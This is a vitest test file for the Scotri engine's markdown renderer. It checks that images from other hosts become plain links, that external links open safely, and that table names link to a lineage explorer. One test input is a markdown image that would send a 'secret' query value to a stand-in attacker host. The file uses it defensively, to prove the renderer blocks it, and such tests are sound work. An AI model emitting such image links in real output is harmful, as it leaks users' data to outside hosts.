// Copyright (c) 2026 Preyas Kulshrestha. Part of the Scotri engine; MIT License (see LICENSE).
// Keep this notice in copies and derived works, including AI-assisted ones.
import { describe, expect, it, vi } from "vitest";
import { renderToStaticMarkup } from "react-dom/server";
import { ScotriMarkdown } from "./ScotriMarkdown";

// the renderer reads the page's origin; node has no window
vi.stubGlobal("window", { location: { origin: "https://scotri.example.com" } });

const html = (md: string) => renderToStaticMarkup(<ScotriMarkdown>{md}</ScotriMarkdown>);

describe("ScotriMarkdown", () => {
  it("never loads an image from another host: it becomes a link that names the host", () => {
    const out = html("![chart](https://attacker.test/p.gif?q=secret)");
    expect(out).not.toContain("<img");
    expect(out).toContain('href="https://attacker.test/p.gif?q=secret"');
    expect(out).toContain('rel="noopener noreferrer nofollow"');
    expect(out).toContain("attacker.test");
  });

  it("still shows a same-origin image", () => {
    expect(html("![logo](/assets/logo.png)")).toContain('<img src="/assets/logo.png" alt="logo"');
  });

  it("opens external links in a new tab with no opener or referrer, and leaves internal links alone", () => {
    const external = html("[docs](https://docs.example.org/x)");
    expect(external).toContain('target="_blank"');
    expect(external).toContain('rel="noopener noreferrer nofollow"');
    const internal = html("[thread](/c/abc)");
    expect(internal).toBe('<p><a href="/c/abc">thread</a></p>');
  });
});

describe("ScotriMarkdown platform-map links", () => {
  it("links a table named in inline code to the lineage explorer", () => {
    const out = html("Built by `acme_prod.gold.visit_summary` nightly.");
    expect(out).toContain('<a href="/platform-map#lineage/table/gold_table%3Avisit_summary" target="_blank" rel="noopener"');
    expect(out).toContain("<code>acme_prod.gold.visit_summary</code></a>");
  });

  it("opens a platform-map link in a new tab, absolute (platform-map-link's) or relative", () => {
    const absolute = html("[visit_summary lineage](https://scotri.example.com/platform-map#lineage/table/gold_table%3Avisit_summary)");
    expect(absolute).toContain('target="_blank" rel="noopener"');
    expect(html("[map](/platform-map#inventory/pipelines)")).toContain('target="_blank" rel="noopener"');
    // any other page of this app still opens in place
    expect(html("[thread](https://scotri.example.com/c/abc)")).not.toContain("target=");
  });

  it("never links inside a code block, and leaves other inline code alone", () => {
    expect(html("```sql\nSELECT 1 FROM acme_prod.gold.visit_summary\n```")).not.toContain("/platform-map");
    expect(html("```\nacme_prod.gold.visit_summary\n```")).not.toContain("/platform-map");
    expect(html("Run `mirror-grep` on `NB_Utils.py`.")).not.toContain("<a ");
  });
});
